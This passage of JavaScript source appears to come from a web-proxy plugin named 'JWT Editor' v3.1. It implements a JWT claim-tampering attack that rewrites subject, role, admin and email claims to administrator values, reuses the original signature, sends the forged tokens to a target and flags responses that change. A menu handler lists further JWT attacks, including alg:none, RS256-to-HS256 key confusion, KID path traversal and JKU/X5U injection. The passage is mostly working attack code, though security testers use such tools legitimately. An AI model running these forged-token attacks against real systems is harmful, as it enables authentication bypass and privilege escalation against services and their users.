    if (!jwtInfo) { callbacks.printOutput("[JWT Editor] No JWT found."); return null; }
    var jwt = parseJWT(jwtInfo.token);
    if (!jwt || !jwt.payload) return null;

    var method = (requestData && requestData.method) || "GET";
    var headers = (requestData && requestData.headers) || {};
    var body = (requestData && requestData.body) || "";
    var baseline = helpers.makeHttpRequest(method, targetURL, headers, body);
    var findings = [];

    // Build claim tampering tests
    var tests = [];
    if (jwt.payload.sub) tests.push({ claim: "sub", original: jwt.payload.sub, tampered: "admin", desc: "Subject -> admin" });
    if (jwt.payload.role) tests.push({ claim: "role", original: jwt.payload.role, tampered: "admin", desc: "Role -> admin" });
    if (jwt.payload.admin !== undefined) tests.push({ claim: "admin", original: jwt.payload.admin, tampered: true, desc: "Admin flag -> true" });
    if (jwt.payload.email) tests.push({ claim: "email", original: jwt.payload.email, tampered: "admin@" + (jwt.payload.email.split("@")[1] || "target.com"), desc: "Email -> admin" });
    // Always try injecting if not present
    if (jwt.payload.admin === undefined) tests.push({ claim: "admin", original: undefined, tampered: true, desc: "Inject admin=true" });
    if (jwt.payload.role === undefined) tests.push({ claim: "role", original: undefined, tampered: "admin", desc: "Inject role=admin" });

    for (var t = 0; t < tests.length; t++) {
        var modified = copyObj(jwt.payload);
        modified[tests[t].claim] = tests[t].tampered;

        var forged = forgeToken(jwt.header, modified, jwt.signature);
        var resp = sendWithForgedToken(method, targetURL, headers, body, jwtInfo.token, forged);
        callbacks.printOutput("[JWT Editor] " + tests[t].desc + ": HTTP " + (resp ? resp.status : "error"));

        if (resp && compareResponses(baseline, resp)) {
            if (resp.body !== baseline.body) {
                callbacks.printOutput("[JWT Editor] FINDING: Claim tampering accepted with different response!");
                helpers.reportFinding("JWT Claim Tampering: " + tests[t].desc, "high",
                    "Tampering the " + tests[t].claim + " claim from '" + tests[t].original + "' to '" + tests[t].tampered +
                    "' returned a different response at " + targetURL + ". This may indicate privilege escalation.",
                    targetURL);
                findings.push({ name: tests[t].desc, severity: "high" });
            }
        }
    }

    callbacks.printOutput("[JWT Editor] === Claim tampering: " + findings.length + " finding(s) ===\n");
    return findings.length > 0 ? findings : null;
});

callbacks.addContextMenuItem("Full JWT Scan", "full-scan");
callbacks.registerContextMenuHandler("full-scan", function(targetURL, requestData) {
    callbacks.printOutput("\n[JWT Editor] === Full JWT Security Scan ===");
    callbacks.printOutput("[JWT Editor] To run a comprehensive scan, use each individual attack from the context menu:");
    callbacks.printOutput("[JWT Editor]   1. Test alg:none Attack");
    callbacks.printOutput("[JWT Editor]   2. Test RS256->HS256 Key Confusion");
    callbacks.printOutput("[JWT Editor]   3. Test KID Path Traversal");
    callbacks.printOutput("[JWT Editor]   4. Test JKU/X5U Injection");
    callbacks.printOutput("[JWT Editor]   5. Test Expired Token Acceptance");
    callbacks.printOutput("[JWT Editor]   6. Test Audience Bypass");
    callbacks.printOutput("[JWT Editor]   7. Test Claim Tampering");
    callbacks.printOutput("[JWT Editor] === Full scan note complete ===\n");
    return null;
});

callbacks.printOutput("[JWT Editor] v3.1 loaded — 8 attack types: alg:none, RS256->HS256, KID traversal, JKU/X5U, expired token, audience bypass, claim tampering, full scan");
